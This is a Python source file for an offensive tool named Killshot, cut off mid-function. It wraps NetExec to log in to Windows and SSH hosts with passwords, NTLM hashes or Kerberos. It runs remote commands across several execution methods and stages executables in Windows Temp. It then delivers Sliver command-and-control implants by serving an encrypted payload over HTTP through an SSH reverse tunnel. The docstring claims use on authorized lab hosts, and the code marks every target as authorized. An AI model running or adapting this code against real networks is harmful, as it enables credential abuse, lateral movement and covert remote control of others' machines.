#!/usr/bin/env python3
"""Killshot authentication and Sliver delivery for authorized lab hosts."""

from __future__ import annotations

import argparse
import base64
import dataclasses
import inspect
import json
import os
from pathlib import Path
import re
import secrets
import shlex
import shutil
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, SimpleHTTPRequestHandler, ThreadingHTTPServer
from typing import Callable
import xml.etree.ElementTree as ET

from gen_stager import render_inline
from killshot_edr import run_with_edr_report
from killshot_execution import ExecutionProvider, ExecutionRequest, NetExecProvider, StageRequest

try:
    from pypsrp.exceptions import WinRMError
except ImportError:  # WinRM support is optional.
    class WinRMError(Exception):
        pass

from killshot import POTATOES
from killshot_module_catalog import MODULES, module_help, module_list
from killshot_nxc_catalog import default_nxc_module_paths, discover_nxc_modules
from killshot_module_specs import (
    ModuleSpecError, get_tool_module_spec, parse_assignments,
)
from killshot_ops import OpsError, SliverOrchestrator, TargetProfile, sha256_file


ANSI = re.compile(r"\x1b\[[0-?]*[ -/]*[@-~]")
PROTOCOLS = ("ssh", "winrm", "smb", "mssql")
NETEXEC_PREFIX = re.compile(r"^(?:SSH|SMB|WINRM|MSSQL|LDAP)\s+\S+\s+\d+\s+\S+\s+(.*)$", re.IGNORECASE)

TOKYO_NIGHT = {
    "+": "\x1b[38;2;158;206;106m",  # green
    "*": "\x1b[38;2;122;162;247m",  # blue
    "!": "\x1b[38;2;224;175;104m",  # yellow
    "-": "\x1b[38;2;247;118;142m",  # red
}
RESET = "\x1b[0m"


@dataclasses.dataclass
class AuthResult:
    success: bool
    output: str
    platform: str


class NetExecRunner:
    def __init__(self, run: Callable[..., subprocess.CompletedProcess] | None = None,
                 *, popen: Callable[..., subprocess.Popen] | None = None,
                 output: Callable[[str], None] | None = None):
        self.run = run
        self.popen = popen or subprocess.Popen
        self.output = output or self._native_output

    @staticmethod
    def _native_output(text: str) -> None:
        sys.stdout.write(text)
        sys.stdout.flush()

    def execute(self, protocol: str, target: str | list[str], username: str, password: str,
                extra: list[str] | None = None, timeout: int = 45,
                key_file: str = "", ntlm_hash: str = "",
                kerberos: bool = False, stream: bool = True) -> subprocess.CompletedProcess:
        if not shutil.which("nxc"):
            raise OpsError("NetExec is not installed (missing 'nxc')")
        credential_path = None
        targets = target if isinstance(target, list) else [target]
        argv = ["nxc", protocol, *targets, "-u", username]
        try:
            if kerberos:
                argv += ["-k", "--use-kcache"]
            elif ntlm_hash:
                fd, name = tempfile.mkstemp(prefix=".killshot-netexec-", text=True)
                credential_path = Path(name)
                os.fchmod(fd, 0o600)
                with os.fdopen(fd, "w", encoding="utf-8") as credential_stream:
                    credential_stream.write(ntlm_hash + "\n")
                argv += ["-H", str(credential_path)]
            elif password:
                fd, name = tempfile.mkstemp(prefix=".killshot-netexec-", text=True)
                credential_path = Path(name)
                os.fchmod(fd, 0o600)
                with os.fdopen(fd, "w", encoding="utf-8") as credential_stream:
                    credential_stream.write(password + "\n")
                argv += ["-p", str(credential_path)]
            else:
                argv += ["-p", ""]
            if key_file:
                argv += ["--key-file", key_file]
            argv += extra or []
            try:
                env = os.environ.copy()
                env.setdefault("FORCE_COLOR", "1")
                env.setdefault("CLICOLOR_FORCE", "1")
                env.setdefault("TERM", "xterm-256color")
                if self.run is not None:
                    return self.run(
                        argv, capture_output=not stream, text=True, timeout=timeout, env=env,
                    )
                process = self.popen(
                    argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                    text=True, env=env, bufsize=1,
                )
                captured: list[str] = []
                assert process.stdout is not None

                def tee_output() -> None:
                    for line in process.stdout:
                        captured.append(line)
                        self.output(line)

                reader = threading.Thread(target=tee_output, daemon=True)
                reader.start()
                process.wait(timeout=timeout)
                reader.join()
                result = subprocess.CompletedProcess(argv, process.returncode, "".join(captured), "")
                result.killshot_streamed = True
                return result
            except subprocess.TimeoutExpired as exc:
                if 'process' in locals():
                    process.kill()
                    process.wait()
                if 'reader' in locals():
                    reader.join()
                raise OpsError(f"{protocol} operation timed out after {timeout} seconds") from exc
        finally:
            if credential_path:
                credential_path.unlink(missing_ok=True)


class KillshotCLI:
    def __init__(self, args: argparse.Namespace, *, runner: NetExecRunner | None = None,
                 execution_provider: ExecutionProvider | None = None,
                 ops_factory=SliverOrchestrator, output: Callable[[str], None] = print):
        self.args = args
        self.runner = runner or NetExecRunner()
        self.execution_provider = execution_provider
        self.ops_factory = ops_factory
        color_mode = getattr(args, "color", "auto")
        self.color = color_mode == "always" or (
            color_mode == "auto" and output is print and sys.stdout.isatty()
            and "NO_COLOR" not in os.environ
        )
        self._output = output
        self.output = self._protocol_output
        self._windows_profile = ""
        self._explicit_output_started = False
        self._nxc_name = ""

    def _styled_output(self, text: str) -> None:
        if not self.color:
            self._output(text)
            return
        lines = []
        for line in str(text).splitlines() or [""]:
            match = re.match(r"^\[([+*!-])\](.*)$", line)
            if match:
                color = TOKYO_NIGHT[match.group(1)]
                line = f"{color}[{match.group(1)}]{RESET}{match.group(2)}"
            lines.append(line)
        self._output("\n".join(lines))

    def _protocol_output(self, text: str) -> None:
        rendered = str(text)
        if getattr(self.args, "protocol", None):
            rendered = self._nxc_result_text(rendered)
        self._styled_output(rendered)

    def _nxc_prefix(self) -> str:
        protocol = (getattr(self.args, "protocol", "") or "KILLSHOT").upper()
        target = str(getattr(self.args, "target", "") or "localhost")
        default_ports = {"SMB": 445, "WINRM": 5985, "SSH": 22, "MSSQL": 1433}
        port = getattr(self.args, "port", None) or default_ports.get(protocol, 0)
        name = self._nxc_name or target
        return f"{protocol:<12}{target:<16}{str(port):<7}{name:<17}"

    def _nxc_result_text(self, text: str) -> str:
        prefix = self._nxc_prefix()
        rendered: list[str] = []
        for line in str(text).splitlines():
            if not line.strip():
                continue
            plain_line = ANSI.sub("", line)
            marker = re.match(r"^\[([+*!-])\]\s*(.*)$", plain_line)
            if marker:
                rendered.append(f"{prefix}[{marker.group(1)}] {marker.group(2)}")
            elif re.match(r"^(SMB|WINRM|SSH|MSSQL)\s+", plain_line):
                rendered.append(line)
            else:
                rendered.append(f"{prefix}[*] {line}")
        return "\n".join(rendered)

    @staticmethod
    def _wait_for_session(ops, session_name: str, timeout: int) -> bool:
        """Poll promptly and always perform a final check at the deadline."""
        deadline = time.monotonic() + timeout
        while True:
            if ops.session_present(session_name):
                return True
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                return ops.session_present(session_name)
            time.sleep(min(0.5, remaining))

    def _protocol_options(self) -> list[str]:
        options: list[str] = []
        if self.args.port:
            options += ["--port", str(self.args.port)]
        if getattr(self.args, "threads", 0):
            options += ["-t", str(self.args.threads)]
        if getattr(self.args, "dns_server", ""):
            options += ["--dns-server", self.args.dns_server]
        if getattr(self.args, "dns_tcp", False):
            options.append("--dns-tcp")
        if getattr(self.args, "shares", False):
            options.append("--shares")
        if getattr(self.args, "smb_sessions", False):
            options.append("--smb-sessions")
        if getattr(self.args, "loggedon_users", False):
            options.append("--loggedon-users")
        if self.args.local_auth and self.args.protocol in {"smb", "winrm", "mssql"}:
            options.append("--local-auth")
        elif self.args.domain and self.args.protocol in {"smb", "winrm", "mssql"}:
            options += ["-d", self.args.domain]
        extras = list(getattr(self.args, "nxc_extra", []))
        has_kdc = any(value.lower() in {"--kdchost", "--kdc-host"} for value in extras)
        target = self.args.target
        if self.args.kerberos and not has_kdc and isinstance(target, str):
            kdc = ""
            config_path = os.environ.get("KRB5_CONFIG", "")
            if config_path.startswith("FILE:"):
                config_path = config_path[5:]
            if config_path:
                try:
                    config_text = Path(config_path).expanduser().read_text(encoding="utf-8")
                except OSError:
                    config_text = ""
                match = re.search(r"^\s*kdc\s*=\s*([^\s#;]+)", config_text, re.MULTILINE | re.IGNORECASE)
                if match:
                    kdc = match.group(1)
            if kdc:
                options += ["--kdcHost", kdc]
        options.extend(extras)
        return options

    def _winrm_client(self):
        try:
            from pypsrp.client import Client
        except ImportError as exc:
            raise OpsError("WinRM transfer requires the pypsrp package") from exc
        port = self.args.port or 5985
        username = self.args.username
        if self.args.domain and not self.args.local_auth and "\\" not in username:
            username = f"{self.args.domain}\\{username}"
        return Client(
            self.args.target, username=username, password=self.args.password,
            port=port, ssl=port == 5986, auth="ntlm", cert_validation=False,
        )

    def _winrm_retry(self, operation: Callable, *, attempts: int = 3):
        transient_markers = (
            "bad http response", "no route to host", "connection reset",
            "connection aborted", "remote end closed connection", "timed out",
            "failed to establish a new connection",
        )
        for attempt in range(1, attempts + 1):
            try:
                return operation()
            except (WinRMError, OSError) as exc:
                transient = any(marker in str(exc).lower() for marker in transient_markers)
                if not transient or attempt == attempts:
                    raise
                self.output(f"[!] Transient WinRM error; retrying connection ({attempt + 1}/{attempts})")
                time.sleep(attempt)

    def _winrm_execute(self, command: str, *, encoding: str = "utf-8",
                       timeout: int | None = None):
        seconds = timeout or self.args.execution_timeout
        outcome = {}

        def invoke() -> None:
            try:
                command_text = command
                detach_prefix = "powershell.exe -NoProfile -NonInteractive -EncodedCommand "
                if command_text.startswith(detach_prefix):
                    encoded = command_text.removeprefix(detach_prefix)
                    command_text = base64.b64decode(encoded).decode("utf-16le")
                script = (
                    f"{command_text}; "
                    "if ($null -ne $LASTEXITCODE -and $LASTEXITCODE -ne 0) "
                    "{ Write-Error ('Remote process exit code: ' + $LASTEXITCODE) }"
                )
                stdout, streams, had_errors = self._winrm_client().execute_ps(script)
                errors = getattr(streams, "error", None)
                if errors is None:
                    stderr = str(streams or "")
                    rc = int(had_errors)
                else:
                    stderr = "\n".join(str(item) for item in errors)
                    rc = int(bool(had_errors or errors))
                outcome["result"] = (stdout, stderr, rc)
            except Exception as exc:
                outcome["error"] = exc

        worker = threading.Thread(target=invoke, daemon=True)
        worker.start()
        worker.join(seconds)
        if worker.is_alive():
            raise OpsError(
                f"WinRM command exceeded {seconds}s; the remote process may still be running"
            )
        if "error" in outcome:
            raise outcome["error"]
        return outcome["result"]

    @staticmethod
    def _windows_console_text(text: str) -> str:
        raw = (text or "").encode("latin-1")
        try:
            return raw.decode("utf-8")
        except UnicodeDecodeError:
            return raw.decode("cp437", errors="replace")

    def _clean(self, text: str) -> str:
        clean = (text or "") if self.color else ANSI.sub("", text or "")
        secrets_to_hide = [self.args.password, getattr(self.args, "ntlm_hash", "")]
        module_name = (self.args.module or "").lower()
        if module_name:
            try:
                spec = get_tool_module_spec(module_name)
                assignments = parse_assignments(self.args.module_vars)
                secrets_to_hide.extend(
                    assignments[name] for name, variable in spec.variables.items()
                    if variable.secret and assignments.get(name)
                )
            except ModuleSpecError:
                pass
        for secret in secrets_to_hide:
            if secret:
                clean = clean.replace(secret, "********")
        controls = (
            r"[\x00-\x08\x0b\x0c\x0e-\x1a\x1c-\x1f\x7f]"
            if self.color else r"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]"
        )
        clean = re.sub(controls, "", clean)
        return clean.strip()

    @staticmethod
    def _filter_clixml(text: str) -> str:
        """Remove PowerShell progress CLIXML while retaining error/warning text."""
        def replace_block(match: re.Match[str]) -> str:
            xml_text = re.sub(r"^\[[+*!-]\]\s*", "", match.group(0))
            try:
                root = ET.fromstring(xml_text)
            except ET.ParseError:
                return ""
            messages: list[str] = []
            for element in root.iter():
                stream = element.attrib.get("S", "").lower()
                if stream not in {"error", "warning"}:
                    continue
                message = " ".join(part.strip() for part in element.itertext() if part.strip())
                message = re.sub(
                    r"_x([0-9A-Fa-f]{4})_",
                    lambda item: chr(int(item.group(1), 16)),
                    message,
                ).strip()
                if message and message not in messages:
                    messages.append(message)
            return "\n".join(messages)

        text = re.sub(
            r"(?m)^\s*(?:\[[+*!-]\]\s*)?#< CLIXML\s*$", "", text or "",
        )
        text = re.sub(
            r"(?:\[[+*!-]\]\s*)?<Objs\b[^>]*>.*?</Objs>", replace_block, text,
            flags=re.IGNORECASE | re.DOTALL,
        )
        return "\n".join(line for line in text.splitlines() if line.strip()).strip()

    @staticmethod
    def _netexec_payload(text: str) -> str:
        """Strip NetExec transport chatter while preserving command/tool output."""
        payload: list[str] = []
        infrastructure = (
            "ssh-", "pwn3d!", "shell access", "executed command",
            "copying \"", "created file \"", "file uploaded successfully",
            "file \"", "winrm has been updated", "winrm service started",
            "winrm is already set up",
        )
        for raw_line in (text or "").splitlines():
            line = raw_line.rstrip()
            match = NETEXEC_PREFIX.match(line)
            if match:
                line = match.group(1).strip()
            elif re.match(r"^(?:SSH|SMB|WINRM)\s+", line, re.IGNORECASE):
                continue
            if not line or any(marker in line.lower() for marker in infrastructure):
                continue
            payload.append(line)
        return KillshotCLI._filter_clixml("\n".join(payload))

    @staticmethod
    def _netexec_command_failed(result: subprocess.CompletedProcess) -> bool:
        text = ((result.stdout or "") + (result.stderr or "")).lower()
        markers = (
            "[-]", "dcom initialization failed", "connection error", "access is denied",
            "access denied", "cannot execute", "operation did not complete",
        )
        return result.returncode != 0 or any(marker in text for marker in markers)

    def _runner_execute(self, *args, **kwargs) -> subprocess.CompletedProcess:
        parameters = inspect.signature(self.runner.execute).parameters.values()
        if not any(parameter.kind == inspect.Parameter.VAR_KEYWORD for parameter in parameters):
            kwargs.pop("stream", None)
        return self.runner.execute(*args, **kwargs)

    def _netexec(self, extra: list[str] | None = None, timeout: int | None = None,
                 stream: bool = False) -> subprocess.CompletedProcess:
        kwargs = {}
        key_file = getattr(self.args, "key_file", "")
        if key_file:
            kwargs["key_file"] = key_file
        ntlm_hash = getattr(self.args, "ntlm_hash", "")
        if ntlm_hash:
            kwargs["ntlm_hash"] = ntlm_hash
        if getattr(self.args, "kerberos", False):
            kwargs["kerberos"] = True
        kwargs["stream"] = True
        options = [*self._protocol_options(), *(extra or [])]
        is_smb_command = self.args.protocol == "smb" and any(flag in options for flag in ("-x", "-X"))
        if is_smb_command and "--exec-method" not in options:
            last_result = None
            for method in ("wmiexec", "smbexec", "atexec", "mmcexec"):
                last_result = self._runner_execute(
                    self.args.protocol, self.args.target, self.args.username, self.args.password,
                    ["--exec-method", method, *options], timeout or self.args.timeout,
                    **kwargs,
                )
                if not self._netexec_command_failed(last_result):
                    return last_result
            return last_result
        return self._runner_execute(
            self.args.protocol, self.args.target, self.args.username, self.args.password,
            options, timeout or self.args.timeout,
            **kwargs,
        )

    def authenticate(self) -> AuthResult:
        result = self._netexec()
        raw = (result.stdout or "") + (result.stderr or "")
        if self.args.kerberos and "KDC_ERR_S_PRINCIPAL_UNKNOWN" in raw:
            result = self._netexec()
            raw = (result.stdout or "") + (result.stderr or "")
        clean = self._clean(raw)
        success = any("[+]" in line for line in clean.splitlines()) or "Pwn3d!" in clean
        if not success:
            detail = self._netexec_payload(clean)
            if detail:
                self.output(detail)
            return AuthResult(False, clean, "unknown")
        platform = "windows" if self.args.protocol in {"smb", "winrm", "mssql"} else self._detect_ssh_platform(clean)
        name_match = re.search(r"\(name:([^\)]+)\)", clean)
        if name_match:
            self._nxc_name = name_match.group(1)
        else:
            columns = re.search(r"^(?:SMB|WINRM|SSH|MSSQL)\s+\S+\s+\d+\s+(\S+)", clean, re.MULTILINE)
            if columns:
                self._nxc_name = columns.group(1)
        if not getattr(self.args, "shares", False) and not getattr(result, "killshot_streamed", False):
            self.output(raw.strip())
        return AuthResult(True, clean, platform)

    def _detect_ssh_platform(self, auth_output: str) -> str:
        if re.search(r"\bWindows\b", auth_output, re.IGNORECASE):
            return "windows"
        probe = self._netexec(["-x", "uname -s"], timeout=max(self.args.timeout, 30))
        clean = self._clean((probe.stdout or "") + (probe.stderr or ""))
        if re.search(r"\b(Linux|Darwin|FreeBSD|OpenBSD|NetBSD)\b", clean, re.IGNORECASE):
            return "linux"
        probe = self._netexec(["-x", "cmd.exe /d /c ver"], timeout=max(self.args.timeout, 30))
        clean = self._clean((probe.stdout or "") + (probe.stderr or ""))
        if re.search(r"Microsoft Windows", clean, re.IGNORECASE):
            return "windows"
        raise OpsError("SSH authentication worked, but target OS detection was inconclusive")

    def _callback(self) -> str:
        if self.args.lhost:
            return self.args.lhost
        if self.args.protocol == "ssh":
            self._ensure_ssh_reverse_tunnel()
            self.output(
                f"[*] SSH sandbox tunnel ready: target 127.0.0.1:{self.args.lport} "
                f"-> local 127.0.0.1:{self.args.lport}"
            )
            return "127.0.0.1"
        import socket
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            sock.connect((self.args.target, self.args.port or 22))
            callback = sock.getsockname()[0]
        except OSError as exc:
            raise OpsError("could not auto-detect LHOST; pass --lhost explicitly") from exc
        finally:
            sock.close()
        self.output(f"[*] Auto-detected LHOST {callback}")
        return callback

    def _ssh_control_path(self) -> Path:
        safe_target = re.sub(r"[^A-Za-z0-9_-]", "-", self.args.target).strip("-") or "target"
        root = Path(os.environ.get("XDG_STATE_HOME", Path.home() / ".local/state"))
        tunnel_dir = root / "killshot" / "tunnels"
        tunnel_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
        return tunnel_dir / f"ssh-{safe_target}-{self.args.port or 22}-{self.args.lport}.sock"

    def _ensure_ssh_reverse_tunnel(self) -> None:
        """Keep a control-master SSH reverse forward alive across both CLI calls."""
        if not shutil.which("ssh"):
            raise OpsError("SSH reverse tunneling requires the 'ssh' client")
        control = self._ssh_control_path()
        destination = f"{self.args.username}@{self.args.target}"
        base = [
            "ssh", "-S", str(control), "-p", str(self.args.port or 22),
            "-o", "StrictHostKeyChecking=accept-new",
        ]
        if self.args.key_file:
            base += ["-i", os.path.expanduser(self.args.key_file), "-o", "BatchMode=yes"]
        check = subprocess.run(
            [*base, "-O", "check", destination], capture_output=True, text=True, timeout=10,
        )
        if check.returncode == 0:
            return
        control.unlink(missing_ok=True)

        command = [
            "ssh", "-M", "-S", str(control), "-fN", "-p", str(self.args.port or 22),
            "-o", "BatchMode=no", "-o", "ExitOnForwardFailure=yes",
            "-o", "StrictHostKeyChecking=accept-new", "-o", "ServerAliveInterval=15",
            "-o", "ServerAliveCountMax=3",
            "-R", f"127.0.0.1:{self.args.lport}:127.0.0.1:{self.args.lport}",
        ]
        if self.args.key_file:
            command += [
                "-i", os.path.expanduser(self.args.key_file),
                "-o", "BatchMode=yes",
            ]
        command.append(destination)
        read_fd = write_fd = None
        try:
            if self.args.password:
                if not shutil.which("sshpass"):
                    raise OpsError("password-authenticated SSH tunneling requires sshpass")
                read_fd, write_fd = os.pipe()
                os.write(write_fd, self.args.password.encode() + b"\n")
                os.close(write_fd)
                write_fd = None
                command = ["sshpass", "-d", str(read_fd), *command]
            result = subprocess.run(
                command, capture_output=True, text=True, timeout=30,
                pass_fds=(read_fd,) if read_fd is not None else (),
            )
        finally:
            if read_fd is not None:
                os.close(read_fd)
            if write_fd is not None:
                os.close(write_fd)
        if result.returncode:
            detail = self._clean(result.stderr or result.stdout)
            raise OpsError(f"could not establish SSH reverse tunnel: {detail}")

    def _profile(self, platform: str) -> TargetProfile:
        profile_target = self.args.target or "standalone"
        profile_protocol = self.args.protocol or "local"
        safe_target = re.sub(r"[^A-Za-z0-9_-]", "-", profile_target).strip("-") or "target"
        return TargetProfile(
            name=f"killshot-{profile_protocol}-{safe_target}"[:64], host=profile_target,
            username=self.args.username or ("local" if self.args.protocol is None else ""),
            authorized=True, auth="prompt",
            ssh_port=self.args.port or 22, callback=self._callback(),
            listener_port=self.args.lport, platform=platform, arch=self.args.arch,
            server_binary=self.args.server_binary,
        )

    def _resolve_windows_profile(self) -> str:
        if self._windows_profile:
            return self._windows_profile
        command = "cmd.exe /d /c echo %USERPROFILE%"
        if self.args.protocol == "winrm":
            stdout, _stderr, rc = self._winrm_execute(command, timeout=30)
            text = stdout
        else:
            result = self._netexec(["-x", command], timeout=30)
            text = self._netexec_payload(self._clean((result.stdout or "") + (result.stderr or "")))
            rc = result.returncode
        profile = next(
            (line.strip() for line in reversed(text.splitlines()) if line.strip()), "",
        )
        if rc or not re.match(r"^[A-Za-z]:\\", profile) or any(
            char in profile for char in '\r\n"'
        ):
            raise OpsError("could not determine the target user's Windows profile")
        self._windows_profile = profile
        return profile

    def _windows_staging(self) -> tuple[str, str]:
        """Return NetExec and command paths for Windows staging on this target."""
        if self.args.remote_dir:
            command_stage = self.args.remote_dir
        else:
            try:
                command_stage = self._resolve_windows_profile()
            except OpsError:
                command_stage = r"C:\Windows\Temp"
        if not re.match(r"^[A-Za-z]:\\", command_stage) or any(
            char in command_stage for char in '\r\n"'
        ):
            raise OpsError("remote directory must be an absolute Windows path without quotes")
        if len(command_stage) > 3:
            command_stage = command_stage.rstrip("\\")
        return command_stage[2:], command_stage

    def _upload_netexec(self, local: Path, remote: str) -> None:
        upload = self._netexec(["--put-file", str(local), remote], timeout=180)
        upload_text = self._clean((upload.stdout or "") + (upload.stderr or ""))
        if upload.returncode != 0 or "[-]" in upload_text:
            detail = self._netexec_payload(upload_text).strip()
            raise OpsError(f"upload failed: {local.name}" + (f" ({detail})" if detail else ""))
        self.output(f"[+] Uploaded {local.name} -> {remote}")

    def _download_netexec(self, remote: str, local: Path, *, announce: bool = True) -> None:
        local.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        download = self._netexec(["--get-file", remote, str(local)], timeout=180)
        download_text = self._clean((download.stdout or "") + (download.stderr or ""))
        if download.returncode != 0 or "[-]" in download_text or not local.is_file():
            raise OpsError(f"download failed: {remote}")
        if announce:
            self.output(f"[+] Downloaded {remote} -> {local}")

    def _provider(self) -> ExecutionProvider:
        if self.execution_provider is None:
            self.execution_provider = NetExecProvider(self._netexec, self._upload_netexec)
        return self.execution_provider

    def _stage_artifact(self, local: Path, remote: str) -> None:
        self._provider().stage(StageRequest(local=local, remote=remote))

    def _execute_runner_command(self, command: str, *, powershell: bool = False) -> None:
        """Stage Killshot's runner, execute one command, and collect its result."""
        runner = Path(__file__).with_name("tools") / "windows" / "command-runner.exe"
        if not runner.is_file():
            raise OpsError(f"command runner not found: {runner}")
        token = secrets.token_hex(4)
        if self.args.protocol in {"smb", "winrm"} and not self.args.remote_dir:
            # Use a stable, profile-independent admin staging directory. NXC
            # transfers address this location through the C$ share.
            remote_stage, command_stage = r"\Windows\Temp", r"C:\Windows\Temp"
        else:
            remote_stage, command_stage = self._windows_staging()
        runner_name = f"killshot-command-runner-{token}.exe"
        remote_runner = rf"{remote_stage}\{runner_name}"
        command_runner = rf"{command_stage}\{runner_name}"
        remote_result = rf"C:\Windows\Temp\killshot-command-{token}.txt"
        transfer_result = remote_result[2:]
        result_dir = Path.home() / "killshot" / "results" / self.args.target
        result_path = result_dir / f"command-{time.strftime('%Y%m%d-%H%M%S')}.txt"
        result_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
        shell = "powershell" if powershell else "cmd"
        encoded = command.encode("utf-8").hex()
        launch = (
            f'cmd.exe /d /s /c ""{command_runner}" --shell {shell} '
            f'--command-hex {encoded} --output "{remote_result}""'
        )
        try:
            self._execute_netexec(
                f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"',
                no_output=True,
            )
            self._stage_artifact(runner, remote_runner)
            self._execute_netexec(launch, tool_output=True, no_output=True)
            result_path.unlink(missing_ok=True)
            last_download_error = None
            for _attempt in range(12):
                try:
                    self._download_netexec(transfer_result, result_path, announce=False)
                    last_download_error = None
                    break
                except OpsError as exc:
                    last_download_error = exc
                    time.sleep(5)
            if last_download_error is not None:
                raise last_download_error
            result = result_path.read_text(encoding="utf-8", errors="replace")
            if not result.strip():
                raise OpsError("command runner produced an empty result")
            self._present_tool_output("command", result, result_dir, result_path)
        finally:
            cleanup = (
                f'cmd.exe /d /c if exist "{command_runner}" del /f /q "{command_runner}" '
                f'& if exist "{remote_result}" del /f /q "{remote_result}"'
            )
            try:
                self._netexec(["-x", cleanup], timeout=15)
            except (OpsError, OSError, subprocess.SubprocessError):
                pass

    def _execute_netexec(self, command: str, *, background: bool = False,
                     tool_output: bool = False, no_output: bool = False,
                     result_output: bool = False) -> str:
        timeout = min(self.args.execution_timeout, 90) if background else self.args.execution_timeout
        result = self._provider().execute(ExecutionRequest(
            command=command, timeout=timeout, no_output=no_output,
        ))
        launch_text = self._clean(result.output)
        payload_text = self._netexec_payload(launch_text)
        display_text = payload_text
        detached_pid = None
        if background:
            pid_match = re.search(
                r"(?im)^(?:\[\+\]\s*)?Detached PID:\s*(\d+)\s*$", display_text,
            )
            if pid_match:
                detached_pid = pid_match.group(1)
                display_text = re.sub(
                    r"(?im)^(?:\[\+\]\s*)?Detached PID:\s*\d+\s*$", "", display_text,
                ).strip()
        if display_text:
            if result_output:
                self._emit_result(display_text)
            else:
                self.output(display_text)
        if detached_pid:
            self.output(f"[+] Detached process started: PID {detached_pid}")
        failure_markers = (
            "cannot execute", "access is denied", "access denied", "is not recognized",
            "operation did not complete",
            "blocked by", "this app has been blocked", "the system cannot find",
        )
        native_failure = (
            "[-]" in payload_text
            or any(marker in launch_text.lower() for marker in failure_markers)
        )
        if result.returncode != 0 or (native_failure and not tool_output):
            raise OpsError("remote execution failed; review the target output above")
        return launch_text

    def _launch_netexec(self, payload: Path, session_name: str, platform: str) -> None:
        if self.args.protocol == "winrm":
            self._launch_winrm(payload, session_name)
            return
        if platform == "windows":
            remote_stage, command_stage = self._windows_staging()
            remote_file = rf"{remote_stage}\{session_name}.exe"
            command_path = rf"{command_stage}\{session_name}.exe"
            self._execute_netexec(
                f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"'
            )
            command = f'cmd.exe /d /c start "" /b "{command_path}"'
        else:
            remote_file = f"/tmp/.{session_name}"
            command = f"chmod 700 {remote_file} && nohup {remote_file} >/dev/null 2>&1 &"
        self._stage_artifact(payload, remote_file)
        self._execute_netexec(command, background=True)

    def _sliver_runner(self, platform: str) -> Path:
        if platform != "windows":
            raise OpsError(
                "the in-memory Sliver runner currently supports Windows targets only"
            )
        runner = Path(__file__).with_name("runner.exe")
        if not runner.is_file():
            raise OpsError(f"Sliver runner not found: {runner}")
        return runner

    def _run_ssh_powershell(self, script: str, *, background: bool = False):
        if self.args.protocol != "ssh":
            raise OpsError("PowerShell standard-input delivery requires SSH")
        command = [
            "ssh", "-p", str(self.args.port or 22),
            "-o", "StrictHostKeyChecking=accept-new",
        ]
        read_fd = None
        if self.args.key_file:
            command += ["-i", os.path.expanduser(self.args.key_file), "-o", "BatchMode=yes"]
        elif self.args.password:
            if not shutil.which("sshpass"):
                raise OpsError("password-authenticated SSH delivery requires sshpass")
            read_fd, write_fd = os.pipe()
            os.write(write_fd, self.args.password.encode() + b"\n")
            os.close(write_fd)
            command = ["sshpass", "-d", str(read_fd), *command]
        else:
            command += ["-o", "BatchMode=yes"]
        command += [
            f"{self.args.username}@{self.args.target}",
            "powershell.exe", "-NoProfile", "-NonInteractive", "-Command", "-",
        ]
        pass_fds = (read_fd,) if read_fd is not None else ()
        try:
            if not background:
                return subprocess.run(
                    command, input=script, capture_output=True, text=True,
                    timeout=self.args.execution_timeout, pass_fds=pass_fds,
                )
            unit = ""
            if shutil.which("systemd-run"):
                unit = f"killshot-ssh-{secrets.token_hex(6)}.scope"
                command = ["systemd-run", "--user", "--scope", "--quiet", f"--unit={unit}", *command]
            with tempfile.NamedTemporaryFile(
                prefix="killshot-ssh-", suffix=".log", delete=False,
            ) as stream:
                os.fchmod(stream.fileno(), 0o600)
                process = subprocess.Popen(
                    command, stdin=subprocess.PIPE, stdout=stream,
                    stderr=subprocess.STDOUT, text=True, start_new_session=True,
                    pass_fds=pass_fds,
                )
                process.killshot_unit = unit
                try:
                    process.stdin.write(script)
                    process.stdin.close()
                except Exception:
                    if unit:
                        subprocess.run(["systemctl", "--user", "stop", unit], capture_output=True)
                    else:
                        process.terminate()
                    raise
                return process
        finally:
            if read_fd is not None:
                os.close(read_fd)

    def _ssh_forward_control(self, action: str, port: int) -> None:
        self._ensure_ssh_reverse_tunnel()
        forward = f"127.0.0.1:{port}:127.0.0.1:{port}"
        result = subprocess.run(
            [
                "ssh", "-S", str(self._ssh_control_path()), "-O", action,
                "-R", forward, f"{self.args.username}@{self.args.target}",
            ],
            capture_output=True, text=True, timeout=15,
        )
        if result.returncode:
            raise OpsError(
                f"SSH payload forwarding failed: {self._clean(result.stderr or result.stdout)}"
            )

    def _launch_ssh_native(self, payload: Path, digest: str):
        runner = self._sliver_runner("windows")
        payload_data = payload.read_bytes()
        payload_route = f"/{secrets.token_hex(16)}.enc"
        served = threading.Event()

        class PayloadHandler(BaseHTTPRequestHandler):
            def do_GET(handler):
                if handler.path != payload_route:
                    handler.send_error(404)
                    return
                handler.send_response(200)
                handler.send_header("Content-Type", "application/octet-stream")
                handler.send_header("Content-Length", str(len(payload_data)))
                handler.end_headers()
                try:
                    handler.wfile.write(payload_data)
                except BrokenPipeError:
                    return
                served.set()

            def log_message(self, _format, *_args):
                return

        bind_address = "0.0.0.0" if self.args.lhost else "127.0.0.1"
        server = ThreadingHTTPServer((bind_address, self.args.http_port), PayloadHandler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        port = server.server_address[1]
        forwarded = False
        try:
            remote_stage, command_stage = self._windows_staging()
            runner_name = f"killshot-runner-{secrets.token_hex(4)}.exe"
            remote_runner = rf"{remote_stage}\{runner_name}"
            command_runner = rf"{command_stage}\{runner_name}"
            self._execute_netexec(f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"')
            self._upload_netexec(runner, remote_runner)
            if not self.args.lhost:
                self._ssh_forward_control("forward", port)
                forwarded = True
            payload_host = self.args.lhost or "127.0.0.1"
            process_command = (
                f"{command_runner} -self -remote http://{payload_host}:{port}{payload_route} "
                f"-sha256 {digest}"
            )
            self._execute_netexec(self._detached_windows_launch(process_command, command_stage), background=True)
            if not served.wait(30):
                raise OpsError("native runner did not fetch the payload within 30 seconds")
            self.output("[+] Native Go runner active; payload delivered over HTTP")
            return None
        finally:
            if forwarded:
                try:
